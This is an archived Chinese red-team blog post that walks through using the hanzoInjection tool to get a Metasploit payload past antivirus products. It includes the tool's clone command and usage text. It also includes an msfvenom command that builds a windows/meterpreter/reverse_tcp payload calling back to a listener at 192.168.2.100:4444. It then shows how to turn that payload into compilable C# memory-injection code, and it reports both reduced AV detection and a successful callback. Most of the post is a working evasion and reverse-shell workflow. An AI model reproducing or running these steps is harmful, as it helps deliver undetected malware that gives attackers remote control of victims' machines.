---
title: bypassAV_hanzoInjection
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/bypassAV_hanzoInjection.html
published_at: '2016-02-18'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: '下载hanzoInjection1git clone https://github.com/P0cL4bs/hanzoInjection.git 使用方式：1234567891011121314151617181920212223242526sage:
  HanzoInjection.exe [Options] [-h]...'
license: 版权归原作者所有
content_hash: sha256:a559ea180afd33af4fa0c0cf45cd57ce7f538fcdd19ee36aa49d798d6bc3424d
---

> **原文标题**：bypassAV_hanzoInjection
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/bypassAV_hanzoInjection.html>
> **发布日期**：2016-02-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 下载hanzoInjection

```crmsh
git clone https://github.com/P0cL4bs/hanzoInjection.git
```

使用方式：

```
sage: HanzoInjection.exe [Options] [-h] [-e] [-o] [-p] [-b]

the HanzoIjection is a tool focused on injecting arbitrary codes in memory to bypass common antivirus solutions.

Developer: Mharcos Nesster (mh4x0f)
Email:mh4root@gmail.com
Site: www.chmodsecurity.com.br

Greetx:  P0cL4bs Team { N4sss , MMXM , Chrislley, MovCode, joridos }
-------------------------------------------------------------------

Arguments Options:

        OPTION        TYPE       DESCRIPTION
       -e,--execute  [.raw]      Name of file.bin, payload metasploit type raw
       -p,--payload  [.raw]      Payload meterpreter type [RAW]  requered parameter -o [output]
       -o,--output   [file.cs]   Output generate project file.cs injection memory payload c#
       -b,--binder   [NULL]      Binder File  EXE  with encrypt file PE not requered paramenter
       -h,--help     [Help]      show this help and exit

Example Usage:

        HanzoInjection.exe -e payload_meterpreter.bin
        HanzoInjection.exe -p meterpreter.bin -o injection_memory.cs
        HanzoInjection.exe -b
```

## 生成paylaod

```routeros
☁  ~  msfvenom -p windows/meterpreter/reverse_tcp lhost=192.168.2.100 lport=4444 -f raw -o ~/Desktop/test.bin
```

检测：

![test.png](./images/01.webp)

使用hanzoInjection生成cs:

```stylus
☁  hanzoInjection [master] wine HanzoInjection.exe -p ~/Desktop/test.bin -o ~/Desktop/test.cs
```

之后使用vs编译cs：

![vs.png](./images/02.webp)

> 如果出现错误，修改编译器允许不安全代码。

生成的文件检测结果:

![bypass.png](./images/03.webp)

虽然还有报毒，但是已经可以过很多杀软了。测试可以上线：

![shangxian.png](./images/04.webp)
